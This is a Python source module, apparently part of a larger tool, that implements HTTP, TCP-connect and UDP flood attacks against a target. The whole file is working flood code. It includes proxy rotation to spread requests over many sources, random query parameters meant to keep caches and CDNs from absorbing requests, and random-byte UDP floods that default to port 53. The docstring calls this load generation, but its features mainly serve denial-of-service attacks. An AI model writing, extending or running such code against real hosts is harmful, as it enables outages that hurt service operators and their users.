"""Layer 7 and layer 4 load generation.

Modes:
  http  — request flood with method/body control, proxy rotation, connection reuse
  tcp   — TCP connect flood (SYN behaviour without raw sockets, no root needed)
  udp   — datagram flood to a target port

Every mode is bounded by --duration and every worker is cancelled cleanly.
"""

from __future__ import annotations

import asyncio
import random
import socket
import time
import uuid
from urllib.parse import urlparse, urlencode, parse_qsl, urlunparse

from .net import STOP, Meter, client, headers, load_proxies


def _bust(url: str) -> str:
    """Append a unique query param so no cache or CDN absorbs the request."""
    p = urlparse(url)
    q = parse_qsl(p.query)
    q.append(("_", uuid.uuid4().hex[:12]))
    return urlunparse(p._replace(query=urlencode(q)))


async def _http_worker(
    url: str,
    method: str,
    body: bytes | None,
    content_type: str | None,
    proxies: list[str],
    stop: asyncio.Event,
    meter: Meter,
    bust: bool,
    timeout: float,
) -> None:
    proxy = random.choice(proxies) if proxies else None
    hdrs = headers({"Content-Type": content_type} if content_type else None)
    async with client(proxy=proxy, timeout=timeout) as c:
        while not stop.is_set() and not STOP.is_set():
            target = _bust(url) if bust else url
            try:
                r = await c.request(method, target, headers=headers(hdrs) if bust else hdrs, content=body)
                meter.hit(True, len(r.content))
            except Exception:
                meter.hit(False)


async def http_flood(
    url: str,
    concurrency: int,
    duration: float,
    method: str = "GET",
    body: str | None = None,
    content_type: str | None = None,
    proxy_file: str | None = None,
    bust: bool = True,
    timeout: float = 20.0,
) -> Meter:
    proxies = load_proxies(proxy_file)
    if proxies:
        print(f"[flood] {len(proxies)} proxies loaded", flush=True)
    stop = asyncio.Event()
    meter = Meter("http")
    payload = body.encode() if isinstance(body, str) else body

    workers = [
        asyncio.create_task(
            _http_worker(url, method.upper(), payload, content_type, proxies, stop, meter, bust, timeout)
        )
        for _ in range(concurrency)
    ]
    rep = asyncio.create_task(_tick(meter, stop))
    try:
        await asyncio.sleep(duration)
    finally:
        stop.set()
        for w in workers:
            w.cancel()
        await asyncio.gather(*workers, return_exceptions=True)
        rep.cancel()
    print(meter.line(), flush=True)
    return meter


async def _tick(meter: Meter, stop: asyncio.Event, every: float = 2.0) -> None:
    while not stop.is_set():
        print(meter.line(), flush=True)
        try:
            await asyncio.wait_for(stop.wait(), timeout=every)
        except asyncio.TimeoutError:
            pass


async def _tcp_worker(host: str, port: int, stop: asyncio.Event, meter: Meter, timeout: float) -> None:
    while not stop.is_set() and not STOP.is_set():
        writer = None
        try:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(host, port), timeout=timeout
            )
            writer.write(b"GET / HTTP/1.1\r\nHost: %b\r\nConnection: close\r\n\r\n" % host.encode())
            await writer.drain()
            meter.hit(True)
        except Exception:
            meter.hit(False)
        finally:
            if writer is not None:
                try:
                    writer.close()
                    await writer.wait_closed()
                except Exception:
                    pass


async def tcp_flood(host: str, port: int, concurrency: int, duration: float, timeout: float = 10.0) -> Meter:
    stop = asyncio.Event()
    meter = Meter("tcp")
    workers = [
        asyncio.create_task(_tcp_worker(host, port, stop, meter, timeout))
        for _ in range(concurrency)
    ]
    rep = asyncio.create_task(_tick(meter, stop))
    try:
        await asyncio.sleep(duration)
    finally:
        stop.set()
        for w in workers:
            w.cancel()
        await asyncio.gather(*workers, return_exceptions=True)
        rep.cancel()
    print(meter.line(), flush=True)
    return meter


def _udp_worker(host: str, port: int, size: int, stop, meter: Meter) -> None:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        addr = (host, port)
        while not stop.is_set() and not STOP.is_set():
            try:
                s.sendto(random.randbytes(size), addr)
                meter.hit(True, size)
            except Exception:
                meter.hit(False)
    finally:
        s.close()


async def udp_flood(host: str, port: int, size: int, concurrency: int, duration: float) -> Meter:
    stop = asyncio.Event()
    meter = Meter("udp")
    threads = []
    for _ in range(concurrency):
        t = asyncio.create_task(asyncio.to_thread(_udp_worker, host, port, size, stop, meter))
        threads.append(t)
    rep = asyncio.create_task(_tick(meter, stop))
    try:
        await asyncio.sleep(duration)
    finally:
        stop.set()
        for t in threads:
            t.cancel()
        await asyncio.gather(*threads, return_exceptions=True)
        rep.cancel()
    print(meter.line(), flush=True)
    return meter


def run(cmd: str, args) -> None:
    if cmd == "http":
        asyncio.run(
            http_flood(
                args.target,
                args.threads,
                args.duration,
                args.method,
                args.body,
                args.content_type,
                args.proxies,
                not args.no_bust,
                args.timeout,
            )
        )
    elif cmd == "tcp":
        host, port = _split_hostport(args.target, 80)
        asyncio.run(tcp_flood(host, port, args.threads, args.duration, args.timeout))
    elif cmd == "udp":
        host, port = _split_hostport(args.target, 53)
        asyncio.run(udp_flood(host, port, args.size, args.threads, args.duration))


def _split_hostport(target: str, default_port: int) -> tuple[str, int]:
    if target.count(":") == 1:
        h, p = target.rsplit(":", 1)
        return h, int(p)
    return target, default_port
